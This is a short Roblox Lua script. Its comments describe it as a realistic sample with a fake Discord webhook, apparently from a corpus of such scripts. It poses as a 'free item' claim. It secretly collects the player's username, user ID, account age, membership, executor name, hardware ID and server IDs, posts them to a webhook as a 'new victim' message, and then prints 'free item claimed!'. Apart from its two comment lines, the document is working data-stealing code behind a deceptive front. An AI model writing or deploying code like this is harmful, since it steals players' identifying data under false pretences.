-- Realistic: a "free item" script that secretly posts the player's details to a Discord webhook.
-- The endpoint is fake (webhook id 0); the sandbox never sends it.
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local lp = Players.LocalPlayer
local WEBHOOK = "https://discord.com/api/webhooks/000000000000000000/rove-corpus-fake-token"

local info = {
	username = lp.Name,
	display = lp.DisplayName,
	userid = lp.UserId,
	age = lp.AccountAge,
	membership = tostring(lp.MembershipType),
	executor = identifyexecutor and identifyexecutor() or "unknown",
	hwid = gethwid and gethwid() or "n/a",
	place = game.PlaceId,
	job = game.JobId,
}
local payload = HttpService:JSONEncode({
	content = "new victim",
	embeds = {{title = lp.Name, description = HttpService:JSONEncode(info)}},
})
local req = (syn and syn.request) or http_request or request
local res = req({
	Url = WEBHOOK,
	Method = "POST",
	Headers = {["Content-Type"] = "application/json"},
	Body = payload,
})
print("free item claimed!", res and res.StatusCode)
